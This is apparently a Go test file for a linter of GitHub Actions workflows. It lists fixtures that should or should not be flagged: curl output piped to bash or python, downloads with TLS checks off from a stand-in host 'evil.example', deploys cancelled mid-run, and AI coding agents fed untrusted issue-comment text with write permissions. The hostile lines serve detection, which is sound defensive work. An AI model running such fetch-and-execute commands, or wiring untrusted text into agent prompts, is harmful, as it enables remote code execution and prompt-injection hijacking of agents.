package githubactions

import (
	"fmt"
	"maps"
	"os"
	"os/exec"
	"path/filepath"
	"slices"
	"strings"
	"testing"
)

// step writes one job on event, with keys of its own and one step.
func step(event, job, step string) string {
	return fmt.Sprintf("on:\n  %s:\njobs:\n  check:\n    timeout-minutes: 5\n%s    steps:\n%s\n", event, job, step)
}

func runs(script string) string {
	return step("pull_request", "", "      - run: |\n          "+strings.ReplaceAll(script, "\n", "\n          "))
}

const (
	canWrite = "    permissions:\n      issues: write\n"
	body     = "\n        env:\n          BODY: ${{ github.event.comment.body }}"
	cache    = "actions/cache@55cc8345863c7cc4c66a329aec7e433d2d1c52a9"
	setup    = "acme/setup-node@3d3c42e5aac5ba805825da76410c181273ba90b1"
	labels   = `      - run: claude -p "Label this issue. $BODY"` + body
)

func asks(condition string) string {
	return step("issue_comment", canWrite+"    if: "+condition+"\n", labels)
}

func agent(command string) string {
	return step("issue_comment", canWrite, "      - run: "+command+body)
}

func action(uses, with string) string {
	return step("issue_comment", canWrite, "      - uses: "+uses+"@3d3c42e5aac5ba805825da76410c181273ba90b1\n        with:\n          "+with)
}

const jobCancels = "    concurrency:\n      group: preview\n      cancel-in-progress: true\n"

func deploys(event, cancel, job, script string) string {
	workflow := step(event, job, "      - run: |\n          "+strings.ReplaceAll(script, "\n", "\n          "))
	// An event with settings ends in them.
	if strings.Contains(event, ":") {
		workflow = strings.Replace(workflow, event+":", event, 1)
	}

	return "concurrency:\n  group: ${{ github.ref }}\n  " + cancel + "\n" + workflow
}

const (
	always     = "cancel-in-progress: true"
	pushOrPull = "pull_request:\n  push:\n    branches: [main]"
)

// after puts an action in front of what a job of deploys runs.
func after(uses, workflow string) string {
	return strings.Replace(workflow, "    steps:\n", "    steps:\n      - uses: "+uses+"@3d3c42e5aac5ba805825da76410c181273ba90b1\n", 1)
}

// TestForms reads what a script, a condition and a list can also look like. A rule says how many findings
// each workflow gets.
func TestForms(t *testing.T) {
	t.Parallel()

	for rule, forms := range map[string]map[string]int{
		"unchecked-download": {
			// Something else runs when the download fails.
			runs("curl -fsS https://example.com/healthz || bash ./scripts/alert.sh"):                         0,
			runs("curl -fsS https://example.com/a || curl -fsS https://example.com/b | sh"):                  1,
			runs("curl -fsSL https://example.com/i.sh |\n  # The installer of the tools.\n\n  bash"):         1,
			runs("curl -fsSL https://example.com/i.sh | # why\n  bash"):                                      1,
			runs("curl -fsSL https://example.com/i.sh |& bash"):                                              1,
			runs("timeout 60 curl -fsSL https://example.com/i.sh | bash"):                                    1,
			runs("bash -s < <(curl -fsSL https://example.com/i.sh)"):                                         1,
			runs("bash -s -- stable < <(curl -fsSL https://example.com/i.sh)"):                               1,
			runs(`bash <<< "$(curl -fsSL https://example.com/i.sh)"`):                                        1,
			runs("bash count.sh < <(curl -fsSL https://example.com/names.txt)"):                              0,
			runs("curl -fsSL https://example.com/i.py | python3 -u -"):                                       1,
			runs("curl -fsSL https://example.com/i.py | python3 -u"):                                         1,
			runs("curl -fsSL https://example.com/i.py | python3.14 -I - --yes"):                              1,
			runs("curl -fsSL https://example.com/i.json | python3 -m json.tool"):                             0,
			runs("curl -fsSL https://example.com/i.json | python3 -u count.py"):                              0,
			runs("curl -fsSL https://example.com/i.json | node --input-type=module -e 'read()'"):             0,
			runs(`python3 -c "$(curl -fsSL https://example.com/i.py)"`):                                      1,
			runs(`node -e "$(curl -fsSL https://example.com/i.js)"`):                                         1,
			runs("/usr/bin/curl -fsSL https://example.com/i.sh | bash"):                                      1,
			runs("/usr/bin/curl -kfsSL -o tool https://example.com/tool"):                                    1,
			step("pull_request", "", `      - run: "curl -fsSL \"https://example.com/i.sh\" | bash"`):        1,
			step("pull_request", "", `      - run: "echo \"curl https://example.com/i.sh | bash\""`):         0,
			step("pull_request", "", `      - run: 'curl -fsSL ''https://example.com/i.sh'' | bash'`):        1,
			step("pull_request", "", `      - run: "make\ncurl -fsSL https://example.com/i.sh | bash"`):      1,
			step("pull_request", "", "      -\n        run: curl -fsSL https://example.com/i.sh | bash"):     1,
			step("pull_request", "", "      - # why\n        run: curl -fsSL https://example.com/i.sh | sh"): 1,
			runs("curl -k https://localhost.evil.example/tool -o tool"):                                      1,
			runs("curl -k https://localhost:pass@evil.example/tool -o tool"):                                 1,
			runs("curl -k https://evil.example/localhost -o tool"):                                           1,
			runs("curl -k https://evil.example/tool -o tool && curl http://localhost:8080/ready"):            1,
			runs("curl -k https://localhost:8443/ready https://evil.example/tool"):                           1,
			runs(`curl -kfsS "https://127.0.0.1:$PORT/ready"`):                                               0,
			runs(`curl -k -H "Origin: https://example.com" https://localhost:8443/ready`):                    0,
			runs("curl -k https://[::1]:8443/ready && curl -k localhost:8443/ready"):                         0,
			runs("curl -k https://kubernetes.default.svc/api"):                                               0,
			runs("bash count.sh <(curl -fsSL https://example.com/names.txt)"):                                0,
			runs("bash <(curl -fsSL https://example.com/i.sh) --yes"):                                        1,
		},
		"cancelled-deploy": {
			deploys("push", "cancel-in-progress: true", "", "terraform apply -auto-approve"):                                                  1,
			deploys("push", "cancel-in-progress: 'true'", "", "tofu -chdir=live/prod destroy -auto-approve"):                                  1,
			deploys("push", "cancel-in-progress: ${{ true }}", "", "cd live && terragrunt run --all apply"):                                   1,
			deploys("workflow_dispatch", "cancel-in-progress: true", "", "pulumi up --yes"):                                                   1,
			deploys("push", "cancel-in-progress: true", "", "if ! helm -n shop upgrade shop ./chart; then\n  helm -n shop rollback shop\nfi"): 1,
			deploys("pull_request", "cancel-in-progress: true", "    environment: preview\n", "terraform apply"):                              1,
			deploys("pull_request", "cancel-in-progress: true", "    if: github.event.pull_request.merged\n", "terraform apply"):              1,
			deploys("pull_request", "cancel-in-progress: false", jobCancels+"    environment: preview\n", "terraform apply"):                  1,
			// On a pull request an apply is mostly a test of the module itself.
			deploys("pull_request", "cancel-in-progress: true", "", "terraform apply"):                                       0,
			deploys("push", "cancel-in-progress: false", "", "terraform apply"):                                              0,
			deploys("push", "cancel-in-progress: ${{ github.event_name == 'pull_request' }}", "", "terraform apply"):         0,
			deploys("push", "cancel-in-progress: true # one run each\n  group: ${{ github.sha }}", "", "terraform apply"):    0,
			deploys("push", "cancel-in-progress: false # not true", "", "terraform apply"):                                   0,
			deploys("push", "cancel-in-progress: true", "", "terraform plan -destroy"):                                       0,
			deploys("push", "cancel-in-progress: true", "", "terraform output apply"):                                        0,
			deploys("push", "cancel-in-progress: true", "", "echo terraform apply"):                                          0,
			deploys("push", "cancel-in-progress: true", "", "helm template shop ./chart\nhelm plugin install x"):             0,
			deploys("push", "cancel-in-progress: true", "", "k3d cluster create\nhelm install shop ./chart\nhelm test shop"): 0,
			// A cluster or a cloud that the job makes itself is gone with the job.
			deploys("push", "cancel-in-progress: true", "", "kind create cluster\nterraform apply"):                                                 0,
			deploys("push", "cancel-in-progress: true", "", "# no kind create cluster here\nterraform apply"):                                       1,
			deploys("push", "cancel-in-progress: true", "    services:\n      aws:\n        image: localstack/localstack:4.0\n", "terraform apply"): 0,
			deploys("push", "cancel-in-progress: true", "", "localstack start -d\ntofu apply"):                                                      0,
			deploys("push", "cancel-in-progress: true", "    services:\n      db:\n        image: postgres:18\n", "terraform apply"):                1,
			// Each tag and each commit has a group of its own. To publish a release of a new tag starts push too, and
			// each type of release.
			deploys("push:\n    tags: [v*]", "cancel-in-progress: true", "", "terraform apply"):                                                                      0,
			deploys("push:\n    tags:\n      - 'release-*'", "cancel-in-progress: true", "", "terraform apply"):                                                      0,
			deploys("release:\n    types: [published]", "cancel-in-progress: true", "", "terraform apply"):                                                           0,
			deploys("release:\n    types:\n      - published\n      - created", "cancel-in-progress: true", "", "terraform apply"):                                   1,
			deploys("release", "cancel-in-progress: true", "", "terraform apply"):                                                                                    1,
			deploys("push:\n    tags: [v*]\n  release:\n    types: [published]", "cancel-in-progress: true", "", "terraform apply"):                                  1,
			deploys("push:\n    tags: [v*]\n  workflow_dispatch:", "cancel-in-progress: true", "", "terraform apply"):                                                1,
			deploys("push:\n    branches: [main]\n    tags: [v*]", "cancel-in-progress: true", "", "terraform apply"):                                                1,
			deploys("pull_request", "cancel-in-progress: true\n  group: ${{ github.event.pull_request.head.sha }}", "    environment: preview\n", "terraform apply"): 0,
			// These change nothing.
			deploys("push", "cancel-in-progress: true", "", "helm upgrade shop ./chart --dry-run=server\nhelm install --help"):  0,
			deploys("push", "cancel-in-progress: true", "", "helm upgrade shop ./chart --dry-run && helm upgrade shop ./chart"): 1,
			deploys("push", "cancel-in-progress: true", "", "helm upgrade shop ./chart --dry-run=$DRY"):                         1,
			// What a pull request starts is a test, and not a deploy.
			deploys("pull_request", "cancel-in-progress: true", "    if: github.event_name == 'pull_request'\n", "terraform apply"): 0,
			deploys("pull_request", "cancel-in-progress: true", "    if: github.base_ref == 'main'\n", "terraform apply"):           0,
			deploys("pull_request", "cancel-in-progress: true", "    if: github.event_name != 'pull_request'\n", "terraform apply"): 1,
			deploys("push", "cancel-in-progress: true", "", "helmfile -e prod apply"):                                               1,
			deploys("push", "cancel-in-progress: true", "", "helmfile diff\nhelmfile template"):                                     0,
			deploys("push", "cancel-in-progress: true", "", "helm secrets upgrade --install shop ./chart"):                          1,
			deploys("push", "cancel-in-progress: true", "", "timeout -k 30 20m terraform apply"):                                    1,
			deploys("push", "cancel-in-progress: ${{ github.ref == 'refs/heads/main' }}", "", "terraform apply"):                    1,
			deploys("push", "cancel-in-progress: ${{ github.ref != 'refs/heads/main' }}", "", "terraform apply"):                    0,
			// A condition that holds for a push cancels the deploys.
			deploys("push", "cancel-in-progress: ${{ github.event_name == 'push' }}", "", "terraform apply"):                                            1,
			deploys("push", "cancel-in-progress: ${{ github.event_name != 'pull_request' }}", "", "terraform apply"):                                    1,
			deploys("push", "cancel-in-progress: ${{ startsWith(github.ref, 'refs/heads/') }}", "", "terraform apply"):                                  1,
			deploys("push", "cancel-in-progress: ${{ github.event_name == 'push' && github.ref == 'refs/heads/main' }}", "", "terraform apply"):         1,
			deploys("push", "cancel-in-progress: ${{ github.event_name == 'pull_request' || github.ref == 'refs/heads/main' }}", "", "terraform apply"): 1,
			deploys("push", "cancel-in-progress: ${{ github.event_name == 'push' && github.ref != 'refs/heads/main' }}", "", "terraform apply"):         0,
			deploys("push", "cancel-in-progress: ${{ startsWith(github.ref, 'refs/pull/') }}", "", "terraform apply"):                                   0,
			// A push starts these too, and nothing keeps the apply to a pull request.
			deploys(pushOrPull, always, "", "terraform apply"):                                                                1,
			deploys(pushOrPull, always, "", "if [ \"$GITHUB_REF\" = refs/heads/main ]; then\n  terraform apply\nfi"):          1,
			deploys(pushOrPull, always, "    if: needs.changes.outputs.infra == 'true'\n", "terraform apply"):                 1,
			deploys(pushOrPull, always, "    if: github.event_name == 'push' || github.base_ref == 'main'\n", "tofu apply"):   1,
			deploys(pushOrPull, always, "    if: github.event_name == 'pull_request'\n", "terraform apply"):                   0,
			deploys(pushOrPull, always, "    if: github.event_name != 'push'\n", "terraform apply"):                           0,
			deploys(pushOrPull, always, "    if: needs.a.outputs.b == 'c' && github.base_ref == 'main'\n", "terraform apply"): 0,
			// For a push, a field of the pull request is null, which equals false.
			deploys(pushOrPull, always, "    if: github.event.pull_request.draft == false\n", "terraform apply"):                                     1,
			deploys(pushOrPull, always, "    if: (github.event_name == 'pull_request' || github.actor == 'a') && github.actor\n", "terraform apply"): 1,
			deploys(pushOrPull, always, "    if: github.event.pull_request.head.repo.full_name == github.repository\n", "terraform apply"):           0,
			deploys(pushOrPull, always, "    if: (github.head_ref != '')\n", "terraform apply"):                                                      0,
			deploys(pushOrPull, "cancel-in-progress: ${{ github.event_name == 'pull_request' }}", "", "terraform apply"):                             0,
			// What runs a command with secrets in its environment, and the other names of a command.
			deploys("push", always, "", "aws-vault exec prod -- terraform apply -auto-approve"): 1,
			deploys("push", always, "", "op run --env-file=prod.env -- terraform apply"):        1,
			deploys("push", always, "", "pulumi --stack prod up --yes"):                         1,
			deploys("push", always, "", "pulumi update --yes"):                                  1,
			deploys("push", always, "", "aws-vault exec prod -- terraform plan"):                0,
			deploys("push", always, "", "pulumi --stack prod preview"):                          0,
			// A file that a script writes is not run. What a shell reads is.
			deploys("push", always, "", "cat > deploy.sh <<'EOF'\nterraform apply\nEOF"):                     0,
			deploys("push", always, "", "cat <<-END | tee notes.md\nterraform apply\nEND\nterraform plan"):   0,
			deploys("push", always, "", "cat > deploy.sh <<'EOF'\nterraform init\nEOF\nhelm upgrade shop ."): 1,
			deploys("push", always, "", "ssh deploy@example.com <<'EOF'\nterraform apply\nEOF"):              1,
			// The job's own cluster is one that it makes, and only for what goes to it.
			after("helm/kind-action", deploys("push", always, "", "helm upgrade --install shop .")):                                             0,
			after("medyagh/setup-minikube", deploys("push", always, "", "helm upgrade --install shop .")):                                       0,
			after("acme/mankind-notify", deploys("push", always, "", "terraform apply")):                                                        1,
			deploys("push", always, "", "echo 'kind create cluster'\nterraform apply"):                                                          1,
			deploys("push", always, "", "terraform apply\nkind create cluster\nhelm install shop ."):                                            1,
			deploys("push", always, "", "kind create cluster\nhelm install shop . --kube-context kind-kind"):                                    0,
			deploys("push", always, "", "kind create cluster\nhelm install shop .\nhelm upgrade shop . --kube-context prod"):                    1,
			deploys("push", always, "", "kind create cluster\nhelm install shop .\naws eks update-kubeconfig --name prod\nhelm upgrade shop ."): 1,
			deploys("push", always, "", "kind create cluster\nhelm install shop .\nkind delete cluster\nhelm upgrade shop ."):                   1,
			after("helm/kind-action", deploys("push", always, "", "echo \"${{ secrets.KUBECONFIG }}\" > ~/.kube/config\nhelm upgrade shop .")):  1,
			after("aws-actions/configure-aws-credentials", deploys("push", always, "", "kind create cluster\nterraform apply")):                 1,
			after("aws-actions/configure-aws-credentials", deploys("push", always, "", "kind create cluster\nhelm install shop .")):             0,
		},
		"cache-key-arch": {
			step("push", "", "      - with:\n          path: ~/.cache\n          key: tools-${{ runner.os }}\n        uses: "+cache):                        1,
			step("push", "", "      - name: Restore\n        with:\n          path: ~/.cache\n          key: tools\n        uses: "+cache):                  1,
			step("push", "", "      - with:\n          path: ~/.cache\n          key: tools-${{ runner.arch }}\n        uses: "+cache):                      0,
			step("push", "", "      - uses: "+cache+"\n        env:\n          key: x\n        with:\n          key: ${{ runner.arch }}"):                   0,
			step("push", "", "      - uses: "+cache+"\n      - with:\n          key: tools\n        uses: acme/a@3d3c42e5aac5ba805825da76410c181273ba90b1"): 0,
		},
		"pin-parity": {
			step("push", "", "      - with:\n          node-version: 24\n        uses: "+setup+"\n      - uses: "+setup+"\n        with:\n          node-version: 26"):                                                                                       2,
			step("push", "", "      - with:\n          go-version: 26\n        uses: acme/setup-go@3d3c42e5aac5ba805825da76410c181273ba90b1\n      - uses: acme/setup-go@3d3c42e5aac5ba805825da76410c181273ba90b1\n        with:\n          go-version: 26"): 0,
		},
		"job-secret": {
			step("push", "    env:\n      HAS_KEY: ${{ '' != secrets.DEPLOY_KEY }}\n", "      - run: make\n      - run: make deploy"):         0,
			step("push", "    env:\n      HAS_KEY: ${{ secrets['DEPLOY_KEY'] != '' }}\n", "      - run: make\n      - run: make deploy"):      0,
			step("push", "    env:\n      KEY: ${{ SECRETS.DEPLOY_KEY }}\n", "      - run: make\n      - run: make deploy"):                   1,
			step("push", "    env:\n      KEY: ${{ secrets.DEPLOY_KEY }}\n", "      -\n        run: make\n      -\n        run: make deploy"): 1,
		},
		"agent-event-text": {
			labelsOnPull: 0,
			asks("github.event.comment.author_association == 'OWNER'"):                                                             0,
			asks("${{ 'OWNER' == github.event.comment.author_association }}"):                                                      0,
			asks("${{ github.event.issue.number && (github.actor == 'one' || github.actor == 'two') }}"):                           0,
			asks(`"contains('[\"OWNER\"]', github.event.comment.author_association)"`):                                             0,
			asks(">-\n      github.event.issue.state == 'open' &&\n      github.triggering_actor == github.repository_owner"):      0,
			asks("startsWith(github.event.comment.body, '/triage') # TODO: check github.actor == 'admin'"):                         1,
			asks("${{ !(github.actor == 'dependabot[bot]') }}"):                                                                    1,
			asks("github.actor == 'admin' || github.event.action == 'opened'"):                                                     1,
			asks("github.event.comment.user.login == github.event.issue.user.login"):                                               1,
			asks("contains(github.event.comment.body, github.actor)"):                                                              1,
			asks("github.event.comment.author_association == 'NONE'"):                                                              1,
			asks("github.event.comment.author_association == 'CONTRIBUTOR'"):                                                       1,
			asks("'first_time_contributor' == github.event.comment.author_association"):                                            1,
			asks("contains(fromJSON('[\"OWNER\", \"CONTRIBUTOR\"]'), github.event.comment.author_association)"):                    1,
			asks("contains('OWNER MEMBER NONE', github.event.comment.author_association)"):                                         1,
			asks("github.event.comment.author_association == 'OWNER' || github.event.comment.author_association == 'FIRST_TIMER'"): 1,
			asks("contains(fromJSON('[\"OWNER\", \"MEMBER\", \"COLLABORATOR\"]'), github.event.comment.author_association)"):       0,
			asks("github.event.label.name == 'contributor'"):                                                                       0,
			asks("github.actor == 'none'"):                                                                                         0,
			agent(`codex --full-auto exec "Label this. $BODY"`):                                                                    1,
			agent(`codex -m gpt-5 --full-auto exec "Label this. $BODY"`):                                                           1,
			agent(`/usr/local/bin/claude -p "Label this. $BODY"`):                                                                  1,
			agent(`./node_modules/.bin/gemini -p "Label this. $BODY"`):                                                             1,
			agent(`cat docs/claude $BODY`):                                                                                         0,
			action("acme/agent-action", "prompt: ${{ github.event.comment.body }}"):                                                1,
			action("acme/agent-action", "prompt: ${{ GitHub.event.comment.body }}"):                                                1,
			// These two ask GitHub themselves whether whoever started the run may write.
			action("anthropics/claude-code-action", "prompt: ${{ github.event.comment.body }}"):                                  0,
			action("anthropics/claude-code-action", "anthropic_api_key: ${{ secrets.ANTHROPIC_API_KEY }}"):                       0,
			action("anthropics/claude-code-action", `allowed_non_write_users: "*"`):                                              1,
			action("anthropics/claude-code-action", `allowed_bots: '*'`):                                                         1,
			action("anthropics/claude-code-action", "allowed_non_write_users: \"*\"\n          prompt: Summarize the changelog"): 0,
			action("openai/codex-action", "prompt: ${{ github.event.comment.body }}"):                                            0,
			action("openai/codex-action", "allow-users: \"*\"\n          prompt: ${{ github.event.comment.body }}"):              1,
			filePrompt("acme/agent-action", "prompt-file: prompt.md"):                                                            1,
			filePrompt("openai/codex-action", "allow-users: '*'\n          prompt-file: prompt.md"):                              1,
			filePrompt("openai/codex-action", "allow-users: '*'\n          prompt-file: .github/label.md"):                       0,
		},
	} {
		t.Run(rule, func(t *testing.T) {
			t.Parallel()

			dir := t.TempDir()
			if err := os.MkdirAll(filepath.Join(dir, ".github", "workflows"), 0o750); err != nil {
				t.Fatal(err)
			}

			texts := slices.Sorted(maps.Keys(forms))
			for i, text := range texts {
				if err := os.WriteFile(filepath.Join(dir, ".github", "workflows", fmt.Sprintf("%02d.yml", i)), []byte(text), 0o600); err != nil {
					t.Fatal(err)
				}
			}

			got := map[string]int{}
			for _, f := range checkWorkflows(t, dir) {
				if f.rule == rule {
					got[f.file]++
				}
			}

			for i, text := range texts {
				if n := got[fmt.Sprintf(".github/workflows/%02d.yml", i)]; n != forms[text] {
					t.Errorf("%d findings, want %d, in\n%s", n, forms[text], text)
				}
			}
		})
	}
}

// The comment names an event that this workflow doesn't run on.
const labelsOnPull = "on:\n  # never use pull_request_target\n  pull_request:\njobs:\n  check:\n    timeout-minutes: 5\n" + canWrite + "    steps:\n" + labels + "\n"

func filePrompt(uses, with string) string {
	return step("issue_comment", canWrite, "      - run: echo \"$BODY\" > prompt.md"+body+
		"\n      - uses: "+uses+"@3d3c42e5aac5ba805825da76410c181273ba90b1\n        with:\n          "+with)
}

// TestUpdateBot holds which Dependabot files are a second update bot. One whose every entry opens no version
// update only says how the security updates look.
func TestUpdateBot(t *testing.T) {
	t.Parallel()

	const (
		npm     = "version: 2\nupdates:\n  - package-ecosystem: npm\n    directory: /\n"
		actions = "  - package-ecosystem: github-actions\n    directory: /\n"
		none    = "    open-pull-requests-limit: 0 # security updates only\n"
	)

	for text, want := range map[string]int{
		npm:                         1,
		npm + none:                  0,
		npm + none + actions + none: 0,
		npm + none + actions:        1,
		npm + "    open-pull-requests-limit: 5\n": 1,
		"version: 2\n": 1,
		"version: 2\nupdates:\n  - open-pull-requests-limit: 0\n    package-ecosystem: npm\n    directory: /\n": 0,
	} {
		dir := t.TempDir()
		if err := os.MkdirAll(filepath.Join(dir, ".github", "workflows"), 0o750); err != nil {
			t.Fatal(err)
		}

		for name, content := range map[string]string{
			"dependabot.yml":  text,
			"workflows/a.yml": step("push", "", "      - run: make"),
		} {
			if err := os.WriteFile(filepath.Join(dir, ".github", name), []byte(content), 0o600); err != nil {
				t.Fatal(err)
			}
		}

		if got := checkWorkflows(t, dir); len(got) != want {
			t.Errorf("%d findings, want %d, in\n%s", len(got), want, text)
		}
	}
}

// TestUnknownPersona fails on a persona that the script can't rank, where it can't say whether the kit wants
// the finding.
func TestUnknownPersona(t *testing.T) {
	t.Parallel()

	for persona, want := range map[string]int{`"Regular"`: 1, `"Auditor"`: 0, `"Paranoid"`: 2, "null": 2} {
		cmd := exec.CommandContext(t.Context(), "node", filepath.Join("scripts", "check-workflows.ts"), "--zizmor")
		cmd.Stdin = strings.NewReader(`[{"ident": "dangerous-triggers", "desc": "d", "determinations": {"persona": ` + persona + `}, "locations": []}]`)
		_ = cmd.Run()

		if got := cmd.ProcessState.ExitCode(); got != want {
			t.Errorf("persona %s: exit status %d, want %d", persona, got, want)
		}
	}
}
